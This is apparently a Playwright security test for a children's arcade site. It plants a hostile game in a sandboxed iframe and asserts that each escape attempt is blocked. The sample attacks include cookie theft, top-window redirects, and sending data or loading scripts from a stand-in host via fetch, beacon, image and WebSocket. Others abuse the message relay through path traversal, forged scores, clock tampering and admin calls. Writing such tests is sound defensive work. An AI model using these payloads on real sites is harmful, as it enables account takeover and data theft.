// A game that means harm, really running in the frame a game from outside gets (an isolated one), with the policy its files carry. It tries what a
// reviewer might miss; the browser and the page must stop it. The check that reads its files first is test/bundle-check.test.ts.
import { test, expect } from "@playwright/test";
import { arcadeEntry, becomeKid, gameFrame, makeFamily } from "./helpers";

const SLUG = "dungeon-crawler", SITE = "http://localhost:4321", GAME = arcadeEntry(SLUG).file;

/** Written into the page itself, as a game would have it (a test tool's own scripts are let off some of the policy). Every answer must be a "no". */
const attacks = async ({ site, other }: { site: string; other: string }) => {
  const out: Record<string, unknown> = {}, wait = (ms: number) => new Promise((r) => setTimeout(r, ms));
  const attempt = async (name: string, f: () => unknown) => { try { out[name] = (await f()) ?? "nothing"; } catch (e) { out[name] = "no"; } };
  const net = (u: string, o?: RequestInit) => fetch(u, o).then((r) => r.status);
  await attempt("cookies", () => document.cookie); await attempt("storage", () => localStorage.length); await attempt("the page", () => parent.document.title); await attempt("moving the page", () => { top!.location.href = "https://elsewhere.invalid/"; return wait(300).then(() => "asked"); });
  await attempt("text as code", () => (0, eval)("1+1"));
  await attempt("the family, straight", () => net(`${site}/api/family/household`, { credentials: "include" }));
  await attempt("sending away", () => net("https://elsewhere.invalid/?a=1", { mode: "no-cors" }));
  await attempt("a beacon away", () => new Promise((yes, no) => { document.addEventListener("securitypolicyviolation", () => no(1), { once: true }); navigator.sendBeacon("https://elsewhere.invalid/", "x"); setTimeout(() => yes("sent"), 800); }));
  await attempt("a picture away", () => new Promise((yes, no) => { const i = new Image(); i.onload = () => yes("loaded"); i.onerror = no; i.src = "https://elsewhere.invalid/p.png?a=1"; }));
  await attempt("a script from away", () => new Promise((yes, no) => { const s = document.createElement("script"); s.onload = () => yes("ran"); s.onerror = no; s.src = "https://elsewhere.invalid/a.js"; document.head.append(s); }));
  await attempt("a server of its own", () => new Promise((yes, no) => { const w = new WebSocket("wss://elsewhere.invalid/"); w.onopen = () => yes("open"); w.onerror = no; }));
  await attempt("a new window", () => { if (!window.open("https://elsewhere.invalid/")) throw 0; return "opened"; });
  await attempt("the camera", () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "on"));
  await attempt("code that stays", () => navigator.serviceWorker.register("sw.js").then(() => "kept"));
  await attempt("another game's page", async () => { const f = document.createElement("iframe"); f.src = other; document.body.append(f); await wait(500); return f.contentDocument!.title; });
  // What the page around the game relays.
  const ask = (m: object) => new Promise<any>((yes) => { const id = `h${Math.random()}`; addEventListener("message", (e) => { if (e.data?.id === id) yes(e.data); }); parent.postMessage({ mg: 1, id, ...m }, "*"); setTimeout(() => yes({ ok: false, status: "silence" }), 1500); });
  const api = (method: string, path: string, body?: object) => async () => { const r = await ask({ type: "api", method, path, body }); if (!r.ok) throw 0; return JSON.stringify(r.json); };
  for (const [name, f] of Object.entries({
    "relay: family": api("GET", "/api/family/household"), "relay: signing in": api("POST", "/api/auth/login", { username: "a", pin: "1234" }), "relay: earning time": api("POST", "/api/family/learn/answer", {}), "relay: the clock": api("POST", "/api/family/play/tick", { sec: -600 }),
    "relay: another game's board": api("POST", "/api/scores", { game: "flappy", score: 99999 }), "relay: reading it": api("GET", "/api/leaderboard?game=flappy&limit=5"), "relay: a room": api("POST", "/api/family/pass", { room: "nexus" }),
    "relay: a path in a path": api("GET", "/api/me/../family/household"), "relay: another site": api("GET", "https://elsewhere.invalid/api/me"), "relay: stopping games": api("POST", "/api/admin/games", { action: "stop", game: "flappy" }),
  })) await attempt(name, f);
  const me = await ask({ type: "api", method: "GET", path: "/api/me" });
  return { out, me: Object.keys(me.json ?? {}).sort(), tooBig: (await ask({ type: "save", value: "x".repeat(70_000) })).data };
};

test("a hostile game gets nowhere: not out of its frame, not to the network, not into the account", async ({ page, context, browserName }) => {
  const f = await makeFamily(context); await becomeKid(context, f);
  // A request the policy stops is announced too, and then fails with "csp". One that had left would fail on the name, which does not exist.
  const left: string[] = []; page.on("requestfailed", (r) => { if (r.url().includes("elsewhere.invalid") && r.failure()?.errorText !== "csp") left.push(`${r.url()} ${r.failure()?.errorText}`); });
  // Its files are answered as the site answers them, policy and all; only what the page says is ours.
  await page.route(`**${GAME}`, async (route) => { const r = await route.fetch(); await route.fulfill({ response: r, body: `<!doctype html><title>x</title><body>hello<script>window.tried = (${attacks})(${JSON.stringify({ site: SITE, other: `${SITE}/arcade/flappy/play` })})</script>` }); });
  await page.goto(`/arcade/${SLUG}/play#play`);
  const frame = await gameFrame(page, SLUG);
  const { out, me, tooBig } = await frame.evaluate(() => (window as any).tried as ReturnType<typeof attacks>);
  expect(Object.keys(out).length).toBeGreaterThan(20);
  for (const [name, answer] of Object.entries(out)) expect(answer, name).toBe("no");
  if (browserName === "chromium") expect(left, "a request left the frame").toEqual([]);
  expect(me).toEqual(["avatar", "avatarColor", "username"]);   // who is playing: the name and the picture, nothing else
  expect(tooBig).toBe(false);
  expect(page.url()).toContain(`/arcade/${SLUG}/play`); await expect(page.locator("#game-frame")).toHaveAttribute("sandbox", "allow-scripts allow-pointer-lock");
});
